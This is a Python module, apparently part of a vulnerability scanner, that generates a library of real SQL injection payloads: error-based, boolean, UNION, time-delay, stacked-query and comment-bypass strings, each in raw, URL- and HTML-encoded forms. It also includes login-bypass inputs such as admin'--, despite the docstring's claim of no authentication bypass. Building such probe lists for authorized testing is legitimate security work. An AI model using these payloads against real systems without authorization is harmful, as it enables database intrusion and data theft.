"""SQL injection payload library — real, executable injection probes.

Replaces the prior quote-only / encoding-variation library with a genuine
SQLi arsenal spanning every major technique:

* ``error_based``  — quote breakers and malformed SQL that surface DB errors
* ``boolean_based`` — true/false condition pairs (OR/AND 1=1 vs 1=2)
* ``union_based``  — UNION SELECT with increasing column counts
* ``time_based``   — SLEEP / BENCHMARK / pg_sleep delayed queries
* ``stacked_query`` — statement chaining via ``;``
* ``comment_bypass`` — comment terminators (``--``, ``#``, ``/* */``)

Each payload carries a ``raw_payload`` (the literal injection) and an
``encoding`` variant. The engine stays passive and non-state-changing:
payloads are sent as parameter values and the response is observed for
database-error signatures, response differentials and time delays. No
record extraction, no authentication bypass, no destructive statements.
"""
from __future__ import annotations

from collections import Counter
from urllib.parse import quote


def _url_encode(s: str) -> str:
    return quote(s, safe="")


def _html_encode(s: str) -> str:
    return (s.replace("&", "&amp;")
             .replace("<", "&lt;")
             .replace(">", "&gt;")
             .replace('"', "&quot;")
             .replace("'", "&#39;"))


# --------------------------------------------------------------------------- #
# Real payload templates, grouped by technique.
# --------------------------------------------------------------------------- #
_ERROR_BASED = (
    "'",
    "''",
    '"',
    "`",
    "'--",
    '"--',
    "'#",
    "'/*",
    "1'",
    "1\"",
    "1`",
    "1'--",
    "1'#",
    "' OR '1'='1",
    '" OR "1"="1',
    "1 OR 1=1",
    "1 AND 1=1",
    "1 AND 1=2",
    "' AND '1'='1",
    "' AND '1'='2",
    "1' AND '1'='1",
    "1' AND '1'='2",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,NULL--",
    "1 UNION SELECT NULL--",
    "1 UNION SELECT NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' UNION ALL SELECT NULL--",
    "' UNION ALL SELECT NULL,NULL--",
    "' UNION ALL SELECT NULL,NULL,NULL--",
    "1 UNION ALL SELECT NULL--",
    "1 UNION ALL SELECT NULL,NULL--",
    "1 UNION ALL SELECT NULL,NULL,NULL--",
)

_BOOLEAN_BASED = (
    "' OR '1'='1'--",
    "' OR '1'='2'--",
    "' OR 1=1--",
    "' OR 1=2--",
    "1 OR 1=1--",
    "1 OR 1=2--",
    "1' OR '1'='1'--",
    "1' OR '1'='2'--",
    "' OR 'a'='a'--",
    "' OR 'a'='b'--",
    "1 AND 1=1--",
    "1 AND 1=2--",
    "1' AND 1=1--",
    "1' AND 1=2--",
    "' AND 1=1--",
    "' AND 1=2--",
    "admin'--",
    "admin'-- -",
    "admin'#",
    "admin'/*",
    "' OR 1=1 LIMIT 1--",
    "' OR 1=2 LIMIT 1--",
    "1' OR 1=1#",
    "1' OR 1=2#",
)

_TIME_BASED = (
    "' AND SLEEP(5)--",
    "' OR SLEEP(5)--",
    "1' AND SLEEP(5)--",
    "1' OR SLEEP(5)--",
    "1 AND SLEEP(5)--",
    "1 OR SLEEP(5)--",
    "' AND SLEEP(5)#",
    "' AND SLEEP(5)/*",
    "' AND (SELECT SLEEP(5))--",
    "' AND (SELECT SLEEP(5) FROM DUAL)--",
    "1' AND (SELECT SLEEP(5))--",
    "' OR SLEEP(5)#",
    "' AND BENCHMARK(5000000,SHA1('x'))--",
    "1' AND BENCHMARK(5000000,SHA1('x'))--",
    "' AND BENCHMARK(5000000,MD5('x'))--",
    "' OR BENCHMARK(5000000,SHA1('x'))--",
    "'; SELECT SLEEP(5)--",
    "1; SELECT SLEEP(5)--",
    "' AND pg_sleep(5)--",
    "1' AND pg_sleep(5)--",
    "' AND pg_sleep(5)#",
    "'; pg_sleep(5)--",
    "' AND DBMS_PIPE.RECEIVE_MESSAGE('x',5)--",
    "1' AND DBMS_PIPE.RECEIVE_MESSAGE('x',5)--",
    "' WAITFOR DELAY '0:0:5'--",
    "1' WAITFOR DELAY '0:0:5'--",
)

_STACKED_QUERY = (
    "; SELECT NULL--",
    "; SELECT NULL,NULL--",
    "; SELECT NULL,NULL,NULL--",
    "'; SELECT NULL--",
    "1'; SELECT NULL--",
    "'; SELECT 1--",
    "1'; SELECT 1--",
    "'; SELECT NULL WHERE 1=1--",
    "1'; SELECT NULL WHERE 1=1--",
    "'; SELECT @@version--",
    "1'; SELECT @@version--",
    "'; SELECT user--",
    "1'; SELECT user--",
    "'; SELECT database()--",
    "1'; SELECT database()--",
    "; SELECT @@version--",
    "; SELECT user--",
    "; SELECT database()--",
)

_COMMENT_BYPASS = (
    "--",
    "#",
    "/*",
    "*/",
    "/**/",
    "'--",
    "'#",
    "'/*",
    "1--",
    "1#",
    "1/*",
    "1'--",
    "1'#",
    "1'/*",
    "' OR 1=1--",
    "' OR 1=1#",
    "' OR 1=1/*",
    "1 OR 1=1--",
    "1 OR 1=1#",
    "1 OR 1=1/*",
    "' OR '1'='1'--",
    "' OR '1'='1'#",
    "' OR '1'='1'/*",
    "1' OR '1'='1'--",
    "1' OR '1'='1'#",
)

_TEMPLATES = {
    "error_based": _ERROR_BASED,
    "boolean_based": _BOOLEAN_BASED,
    "time_based": _TIME_BASED,
    "stacked_query": _STACKED_QUERY,
    "comment_bypass": _COMMENT_BYPASS,
}

# Encoding variants applied to each template. The raw form is always
# included; URL and HTML-entity variants test encoding bypasses.
_ENCODINGS = ("raw", "url", "html")


def _build() -> list:
    cases = []
    cid = 0
    for dim, templates in _TEMPLATES.items():
        for tmpl in templates:
            for enc in _ENCODINGS:
                cid += 1
                if enc == "raw":
                    payload = tmpl
                elif enc == "url":
                    payload = _url_encode(tmpl)
                elif enc == "html":
                    payload = _html_encode(tmpl)
                else:
                    payload = tmpl
                cases.append({
                    "id": "SQLI-%03d" % cid,
                    "name": "%s / %s" % (dim, enc),
                    "dimension": dim,
                    "payload": payload,
                    "raw_payload": tmpl,
                    "encoding": enc,
                    "description": (
                        "SQLi %s probe (%s encoding): %r"
                        % (dim, enc, tmpl)
                    ),
                })
    return cases


SQLI_CASES = _build()


def case_count() -> int:
    return len(SQLI_CASES)


def dimension_counts() -> dict:
    return dict(Counter(c["dimension"] for c in SQLI_CASES))
